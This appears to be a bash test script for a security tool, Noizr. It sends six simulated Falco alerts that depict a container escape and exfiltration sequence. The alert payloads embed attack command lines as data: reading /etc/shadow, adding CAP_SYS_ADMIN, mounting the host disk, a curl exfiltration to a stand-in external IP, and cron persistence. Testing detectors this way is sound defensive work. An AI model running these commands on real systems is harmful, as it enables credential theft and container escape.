#!/bin/bash

# Noizr Attack Simulation Test Script
# This script simulates a container escape and data exfiltration attack pattern

# Configuration
API_ENDPOINT="${NOIZR_ENDPOINT:-http://localhost:8080/api/events/falco}"
CREDENTIALS="${NOIZR_CREDENTIALS:-local:dev-token}"  # cluster name and token
DELAY_BETWEEN_EVENTS=7  # seconds between events

# Text formatting
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[0;33m'
BLUE='\033[0;34m'
NC='\033[0m' # No Color

echo -e "${BLUE}=== Noizr Attack Simulation Script ===${NC}"
echo -e "${YELLOW}Sending attack sequence to: ${API_ENDPOINT}${NC}"
echo -e "${YELLOW}Using ${DELAY_BETWEEN_EVENTS}s delay between events${NC}"
echo ""

# Function to send an event and report status
send_event() {
  local stage=$1
  local description=$2
  local payload=$3
  
  echo -e "${YELLOW}[Stage ${stage}] ${description}...${NC}"
  
  response=$(curl -s -o /dev/null -w "%{http_code}" -X POST ${API_ENDPOINT} \
    -u "${CREDENTIALS}" \
    -H "Content-Type: application/json" \
    -d "${payload}")
    
  if [[ $response == "200" ]]; then
    echo -e "${GREEN}✓ Event sent successfully (HTTP ${response})${NC}"
  else
    echo -e "${RED}✗ Failed to send event (HTTP ${response})${NC}"
  fi
  
  echo ""
  sleep ${DELAY_BETWEEN_EVENTS}
}

# Stage 1: Initial Access - Suspicious Shell Execution
timestamp=$(date -u +"%Y-%m-%dT%H:%M:%SZ")
payload='{
  "output": "Shell spawned in a container (user=root container_id=abc123 container_name=webapp image=webapp:latest shell=bash parent=sshd cmdline=bash -i)",
  "priority": "Warning",
  "rule": "Terminal shell in container",
  "source": "syscall",
  "time": "'${timestamp}'",
  "output_fields": {
    "container.id": "abc123",
    "container.image.repository": "webapp",
    "container.image.tag": "latest",
    "container.name": "webapp",
    "evt.time": "'${timestamp}'",
    "proc.cmdline": "bash -i",
    "proc.name": "bash",
    "proc.pname": "sshd",
    "user.name": "root"
  }
}'
send_event "1" "Initial Access - Suspicious Shell Execution" "${payload}"

# Stage 2: Reconnaissance - Sensitive Files Access
timestamp=$(date -u +"%Y-%m-%dT%H:%M:%SZ")
payload='{
  "output": "Sensitive file opened for reading by non-trusted program (user=root program=cat container_id=abc123 file=/etc/shadow)",
  "priority": "Warning",
  "rule": "Read sensitive file untrusted",
  "source": "syscall",
  "time": "'${timestamp}'",
  "output_fields": {
    "container.id": "abc123",
    "container.image.repository": "webapp",
    "container.name": "webapp",
    "evt.time": "'${timestamp}'",
    "fd.name": "/etc/shadow",
    "proc.cmdline": "cat /etc/shadow",
    "proc.name": "cat",
    "user.name": "root"
  }
}'
send_event "2" "Reconnaissance - Sensitive Files Access" "${payload}"

# Stage 3: Privilege Escalation - Capabilities Change
timestamp=$(date -u +"%Y-%m-%dT%H:%M:%SZ")
payload='{
  "output": "Capability added to process (user=root container_id=abc123 capability=CAP_SYS_ADMIN prog=setcap parent=bash)",
  "priority": "Critical",
  "rule": "Modify capability",
  "source": "syscall",
  "time": "'${timestamp}'",
  "output_fields": {
    "capability.action": "added",
    "capability.name": "CAP_SYS_ADMIN",
    "container.id": "abc123",
    "container.name": "webapp",
    "evt.time": "'${timestamp}'",
    "proc.cmdline": "setcap cap_sys_admin+ep /usr/bin/python3",
    "proc.name": "setcap",
    "proc.pname": "bash",
    "user.name": "root"
  }
}'
send_event "3" "Privilege Escalation - Capabilities Change" "${payload}"

# Stage 4: Container Escape Attempt - Mount Operation
timestamp=$(date -u +"%Y-%m-%dT%H:%M:%SZ")
payload='{
  "output": "Mount operation performed in container (user=root container_id=abc123 command=mount /dev/sda1 /host_mnt)",
  "priority": "Critical",
  "rule": "Launch Privileged Container",
  "source": "syscall",
  "time": "'${timestamp}'",
  "output_fields": {
    "container.id": "abc123",
    "container.name": "webapp",
    "evt.time": "'${timestamp}'",
    "proc.cmdline": "mount /dev/sda1 /host_mnt",
    "proc.name": "mount",
    "proc.pname": "bash",
    "user.name": "root"
  }
}'
send_event "4" "Container Escape Attempt - Mount Operation" "${payload}"

# Stage 5: Data Exfiltration - Suspicious Outbound Connection
timestamp=$(date -u +"%Y-%m-%dT%H:%M:%SZ")
payload='{
  "output": "Outbound connection to C2 server detected (user=root container_id=abc123 connection=192.168.1.10:38642->203.0.113.100:8888)",
  "priority": "Critical",
  "rule": "Suspicious outbound connection",
  "source": "syscall", 
  "time": "'${timestamp}'",
  "output_fields": {
    "container.id": "abc123",
    "container.name": "webapp",
    "evt.time": "'${timestamp}'",
    "fd.name": "192.168.1.10:38642->203.0.113.100:8888",
    "fd.sip": "192.168.1.10",
    "fd.sport": 38642,
    "fd.dip": "203.0.113.100",
    "fd.dport": 8888,
    "proc.cmdline": "curl -X POST https://203.0.113.100:8888/data --data-binary @/host_mnt/etc/passwd",
    "proc.name": "curl",
    "user.name": "root"
  }
}'
send_event "5" "Data Exfiltration - Suspicious Outbound Connection" "${payload}"

# Stage 6: Persistence - Cron Job Creation
timestamp=$(date -u +"%Y-%m-%dT%H:%M:%SZ")
payload='{
  "output": "Cron job creation detected (user=root container_id=abc123 command=crontab file=/tmp/payload)",
  "priority": "Warning",
  "rule": "Schedule cron jobs",
  "source": "syscall",
  "time": "'${timestamp}'",
  "output_fields": {
    "container.id": "abc123",
    "container.name": "webapp", 
    "evt.time": "'${timestamp}'",
    "proc.cmdline": "crontab /tmp/payload",
    "proc.name": "crontab",
    "user.name": "root"
  }
}'
send_event "6" "Persistence - Cron Job Creation" "${payload}"

echo -e "${BLUE}=== Attack simulation complete ===${NC}"
echo -e "${YELLOW}Events have been sent to Noizr. Check the processor output for analysis results.${NC}"
